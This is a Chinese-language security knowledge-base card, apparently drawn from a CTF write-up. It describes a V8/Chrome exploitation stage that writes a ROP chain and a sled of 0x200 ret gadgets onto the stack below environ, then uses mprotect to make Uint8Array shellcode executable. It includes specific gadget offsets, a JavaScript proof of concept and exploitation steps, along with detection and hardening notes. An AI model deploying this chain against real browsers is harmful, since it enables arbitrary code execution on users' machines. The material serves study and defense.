---
id: binary-pwn-browser-v8-retn-sled-stack-rop-mprotect-shellcode
title: V8 6.7 后 code 不可写时的栈 ROP：把 0x200 个 retn 滑板与 pop rdi/rsi/rdx + mprotect 链铺在 environ 之下，程序返回沿 retn 滑入链并把 Uint8Array 里的 shellcode 页改为 RWX
type: scenario
domain: binary
path: binary/pwn/browser
technique: retn-sled-environ-stack-rop-mprotect-uint8array-shellcode
tags:
- binary
- pwn
- browser
- v8
- chrome
- rop
- ret-sled
- mprotect
- shellcode
- stack
- environ
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1397
  verified_at: '2026-12-19T23:07:36+08:00'
  notes: 已对照原文与图 23/24 核对：6.7 之前 code 可写、之后需 ROP 的动机、gadget 偏移（retn 0x263d061、pop rdi 0x264bdcc、pop rsi 0x267e82e、pop rdx 0x26a8d66、mprotect 0x88278f0）、Uint8Array(2048) 与 sc_addr=readq(leak_ptr(sc_array)-1+0x68)、ROP 数组顺序与 0x200 个 retn 滑板、图 23 environment/黄框 retn 示例、图 24 弹出计算器均与原文/截图一致；触发时机原文未详述，卡内已注明需实测并标 medium。未复现
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-retn-sled-stack-rop-mprotect-shellcode/
draft: false
kb_aliases:
- 0x200 个 retn 栈滑板
- nop 变量实为 ret 指令
- mprotect(4096, 7) 改 shellcode 页 RWX
- Uint8Array +0x68 取 shellcode 地址
- code 不再可写需 ROP
- chrome 二进制 gadgets 栈 ROP
---

## 一句话结论

V8 从 6.7 起 function 的 code 不再可写，无法再把 shellcode 直接写进 JIT 代码页；在拿到任意读写与栈地址（environ）后，把 `[pop rdi, sc_addr, pop rsi, 4096, pop rdx, 7, mprotect, sc_addr]` 的 ROP 链写到栈上 `stack_ptr - 8*len` 处，再向低地址续写 0x200 个 `retn`（原文变量名 nop，实际是 ret 指令）当滑板；程序栈执行到 retn 时沿一串 ret 滑入 ROP 链，`mprotect(sc_addr, 4096, 7)` 把 Uint8Array 里的 shellcode 页改为 RWX 后跳入执行。

## 原理

- **动机**：原文指出 6.7 之前的 V8 function 的 code 可写，可直接在 code 写 shellcode 再调用该 function 执行；之后 V8 启用新安全特性使 code 不再可写，需要改用 ROP 绕过（原文引用了引入该特性的 V8 commit）。
- **gadget 来自 chrome 二进制**（bin_base 已泄，见关联卡；均为 bin_base 相对偏移的原文取值）：retn 0x263d061、pop rdi 0x264bdcc、pop rsi 0x267e82e、pop rdx 0x26a8d66、mprotect 0x88278f0。
- **shellcode 地址**：`let sc_array = new Uint8Array(2048);` 写入 shellcode 字节；`sc_addr = readq((leak_ptr(sc_array) - 1n + 0x68n))` —— 该版本 JSTypedArray 对象 +0x68 处是数据指针字段（leak_ptr(sc_array) 带 tag，减 1 得对象首地址）。
- **铺链**：`rop_start = stack_ptr - 8n * BigInt(rop.length)`；从 rop_start 起用 writeq 逐 8 字节写 ROP 链；再 `for (i<0x200) { rop_start -= 8n; writeq(rop_start, nop); }` 在链的低地址方向写 0x200 个 retn。
- **滑板原理**：原文图 23 示例——红框处是 environment（environ 指向的环境变量区），上面（低地址）黄框是写入的 0x200 个 retn；「当程序栈执行到 retn，它就会一直往下 retn，直到开始执行我们的 rop，最终执行到 shellcode」。即栈上落入该区域的返回地址会一路 ret 穿过 sled 走到 ROP 链。注意 nop 变量存的其实是 retn 地址而不是 0x90。
- **mprotect 参数**：rdi=sc_addr、rsi=4096、rdx=7（PROT_READ|WRITE|EXEC）→ `mprotect(sc_addr, 4096, 7)`，随后 ret 到 sc_addr 执行 shellcode（原文以弹出计算器证明，图 24）。
- **触发时机**：原文未详述 ROP 链何时被命中（只说栈执行到 retn 会一路滑下）；图 24 为运行 `./chrome index.html` 后计算器弹出（原文标题栏显示题目虚拟机在运行）。复现需按目标环境确认返回路径，故本卡 confidence 标 medium。

## 触发条件

- 已有任意地址读写（readq/writeq）与 chrome 基址、栈地址（environ 读出的 stack_ptr）——见关联卡。
- V8 ≥ 6.7（code 不可写，无法写 JIT 代码页）；原文环境为 Linux Chrome（libc-2.27），未声明受影响版本区间，不设 affected_versions。
- chrome 二进制内各 gadget 与 mprotect 偏移已知（同版本）；sc_addr 可由 JSTypedArray 对象 +0x68 字段读出。
- 程序后续会把栈上的返回地址弹到已写的 sled 区域内（原文未给出精确触发点，需实测）。

## 利用步骤

1. 写 shellcode 到 `new Uint8Array(2048)`；`sc_addr = readq(leak_ptr(sc_array) - 1n + 0x68n)`。
2. 在 chrome 二进制里取 retn 及 pop rdi / pop rsi / pop rdx / mprotect 的偏移，加 bin_base 得地址。
3. 组链 `rop = [pop_rdi, sc_addr, pop_rsi, 4096n, pop_rdx, 7n, mprotect, sc_addr]`。
4. `rop_start = stack_ptr - 8n*BigInt(rop.length)`，用 writeq 把链写到 stack_ptr 下方（低地址）。
5. 继续向低地址写 0x200 个 retn（ret 滑板）。
6. 待程序返回进入 sled → 滑到 ROP → mprotect 页面 RWX → 跳 sc_addr 执行 shellcode。

## PoC

```javascript
let nop      = bin_base + 0x263d061n;   // 实为 ret 指令，不是 0x90
let pop_rdi  = bin_base + 0x264bdccn;
let pop_rsi  = bin_base + 0x267e82en;
let pop_rdx  = bin_base + 0x26a8d66n;
let mprotect = bin_base + 0x88278f0n;

let sc_array = new Uint8Array(2048);
for (let i = 0; i < sc.length; i++) sc_array[i] = sc[i];
let sc_addr = readq((leak_ptr(sc_array) - 1n + 0x68n));

let rop = [pop_rdi, sc_addr, pop_rsi, 4096n, pop_rdx, 7n, mprotect, sc_addr];
let rop_start = stack_ptr - 8n * BigInt(rop.length);
for (let i = 0; i < rop.length; i++) writeq(rop_start + 8n * BigInt(i), rop[i]);
for (let i = 0; i < 0x200; i++) { rop_start -= 8n; writeq(rop_start, nop); }
```

说明：偏移来自原文所用 chrome 构建；pop rdi/rsi/rdx 与 mprotect 均为 chrome 二进制内地址（不是 libc）。

## 变体与关联

- **同路线对比**：[[binary-pwn-browser-v8-arb-rw-libc-environ-stack-rop-mprotect-shellcode]]（printf GOT 泄 libc + `add rsp 0x78` 跳过易失槽的 gadget）；[[binary-pwn-browser-v8-array-from-oob-spray-backingstore-heap-scan-libc-environ-stack-spray-rop]]（chunk 扫描泄 main_arena + 0x100 个 ret 栈喷 + libc gadgets）；本卡是 builtin→bin_base 泄露 + chrome 二进制 gadgets + 0x200 个 retn 滑板。
- **前置**：[[binary-pwn-browser-v8-chrome-builtin-trampoline-cxa-finalize-got-libc-environ-leak]]（bin_base / libc / stack_ptr）、[[binary-pwn-browser-v8-onheap-float64array-backingstore-base-pointer-arb-rw]]（readq/writeq）。
- **边界**：偏移与 chrome 版本绑定；触发时机（返回地址落入滑板）依赖运行时栈布局，原文未给出精确说明；Wasm RWX 页路线可替代（本环境未用）。

## 检测与防御

- **检测**：environ 读后对栈区大量 8 字节写；栈上出现连续 ret gadget 地址；mprotect 对非文件映射/堆页授予 W+X 随后执行该页。
- **加固**：及时更新浏览器使偏移失效；CFI/CET、栈保护、沙箱、seccomp 禁止 mprotect PROT_EXEC；W^X。
